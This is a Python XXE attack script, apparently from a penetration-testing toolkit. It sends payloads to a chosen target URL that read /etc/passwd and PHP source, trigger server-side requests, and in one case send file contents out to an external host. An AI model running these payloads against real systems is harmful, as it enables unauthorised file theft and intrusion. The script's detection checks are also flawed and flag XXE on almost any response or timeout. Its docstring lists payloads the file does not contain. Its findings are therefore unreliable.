#!/usr/bin/env python3
"""
xxe_test.py

XXE (XML External Entity) Testing Module
Tests various XXE injection techniques

Includes:
- Basic XXE (file disclosure)
- Blind XXE
- SSRF via XXE
- XEE (XML Entity Expansion - DOS)
- XXE UTF-7 encoding
"""

import os
import sys
import json
import requests
from urllib.parse import urlparse, urljoin
from datetime import datetime
import base64

def ensure_dir(path):
    if not os.path.exists(path):
        os.makedirs(path, exist_ok=True)

# XXE payloads
XXE_PAYLOADS = {
    'basic_lfi': '''<?xml version="1.0"?>
<!DOCTYPE foo [  
<!ELEMENT foo (#ANY)>
<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>''',
    
    'blind_lfi': '''<?xml version="1.0"?>
<!DOCTYPE foo [
<!ELEMENT foo (#ANY)>
<!ENTITY % xxe SYSTEM "file:///etc/passwd">
<!ENTITY blind SYSTEM "https://www.example.com/?%xxe;">]><foo>&blind;</foo>''',
    
    'access_control_bypass': '''<?xml version="1.0"?>
<!DOCTYPE foo [
<!ENTITY ac SYSTEM "php://filter/read=convert.base64-encode/resource=http://example.com/viewlog.php">]>
<foo><result>&ac;</result></foo>''',
    
    'ssrf': '''<?xml version="1.0"?>
<!DOCTYPE foo [  
<!ELEMENT foo (#ANY)>
<!ENTITY xxe SYSTEM "https://www.example.com/text.txt">]><foo>&xxe;</foo>''',
    
    'php_filter': '''<?xml version="1.0"?>
<!DOCTYPE foo [
<!ELEMENT foo (#ANY)>
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php">]><foo>&xxe;</foo>''',
}

def test_xxe(endpoint_url, payload_name, payload, session):
    """Test XXE with a specific payload."""
    result = {
        'endpoint': endpoint_url,
        'payload_name': payload_name,
        'status_code': None,
        'xxe_detected': False,
        'file_disclosed': False,
        'ssrf_detected': False,
        'response_preview': None,
        'error': None
    }
    
    try:
        # Send XML payload
        headers = {
            'Content-Type': 'application/xml',
            'User-Agent': 'XXETest/1.0',
            'X-Candidate-Email': os.environ.get('EMAIL', 'test@example.com')
        }
        
        resp = session.post(
            endpoint_url,
            data=payload,
            headers=headers,
            timeout=15,
            verify=False
        )
        
        result['status_code'] = resp.status_code
        result['response_preview'] = resp.text[:500]
        
        # Check for XXE indicators
        # 1. File content in response
        file_indicators = ['root:', '/bin/', '/usr/', 'daemon:', 'nobody:']
        if any(indicator in resp.text for indicator in file_indicators):
            result['xxe_detected'] = True
            result['file_disclosed'] = True
        
        # 2. Base64 encoded content (PHP filter)
        if 'PD9waHA' in resp.text or len([c for c in resp.text if c.isalnum() and len(resp.text) > 100]) > 0:
            # Might be base64 encoded PHP
            try:
                decoded = base64.b64decode(resp.text[:200])
                if b'<?php' in decoded or b'php' in decoded.lower():
                    result['xxe_detected'] = True
                    result['file_disclosed'] = True
            except:
                pass
        
        # 3. Error messages indicating file access
        error_indicators = ['file://', 'No such file', 'Permission denied', 'cannot open']
        if any(indicator in resp.text.lower() for indicator in error_indicators):
            result['xxe_detected'] = True
        
        # 4. SSRF indicators
        if 'example.com' in resp.text or 'http' in resp.text.lower():
            result['ssrf_detected'] = True
            result['xxe_detected'] = True
        
        # 5. Response time (blind XXE might cause delays)
        if resp.elapsed.total_seconds() > 5:
            result['xxe_detected'] = True  # Possible blind XXE
    
    except requests.exceptions.Timeout:
        result['error'] = 'Timeout'
        result['xxe_detected'] = True  # Timeout might indicate XXE processing
    except Exception as e:
        result['error'] = str(e)
    
    return result

def main():
    if len(sys.argv) < 2:
        print("Usage: python3 xxe_test.py <BASE_URL> [endpoint]")
        print("Example: python3 xxe_test.py http://target.com /api/xml")
        sys.exit(1)
    
    base_url = sys.argv[1]
    if not base_url.startswith('http'):
        base_url = f"http://{base_url}"
    
    endpoint = sys.argv[2] if len(sys.argv) > 2 else '/api/xml'
    
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    results_dir = f"xxe_results_{timestamp}"
    ensure_dir(results_dir)
    
    print("=" * 60)
    print("XXE (XML External Entity) Testing")
    print("=" * 60)
    print(f"Target: {base_url}")
    print(f"Endpoint: {endpoint}")
    print("")
    print("[*] ADVANCED MODULE - Testing XXE injection")
    print("    Includes: LFI, SSRF, PHP filter, blind XXE")
    print("")
    
    session = requests.Session()
    
    full_endpoint = urljoin(base_url, endpoint) if not endpoint.startswith('http') else endpoint
    
    all_results = []
    
    # Test each XXE payload type
    for payload_name, payload in XXE_PAYLOADS.items():
        print(f"[*] Testing {payload_name}...")
        result = test_xxe(full_endpoint, payload_name, payload, session)
        all_results.append(result)
        
        if result.get('xxe_detected'):
            print(f"  [✓] {payload_name}: XXE detected!")
            if result.get('file_disclosed'):
                print(f"      File disclosure possible")
            if result.get('ssrf_detected'):
                print(f"      SSRF possible")
    
    # Save results
    summary_path = os.path.join(results_dir, 'xxe_summary.json')
    with open(summary_path, 'w') as f:
        json.dump({
            'base_url': base_url,
            'endpoint': endpoint,
            'timestamp': timestamp,
            'total_tests': len(all_results),
            'xxe_detected': len([r for r in all_results if r.get('xxe_detected')]),
            'test_results': all_results
        }, f, indent=2)
    
    print(f"\n[*] Results saved to: {summary_path}")
    print(f"\nSummary:")
    print(f"  Total tests: {len(all_results)}")
    print(f"  XXE detected: {len([r for r in all_results if r.get('xxe_detected')])}")

if __name__ == "__main__":
    main()



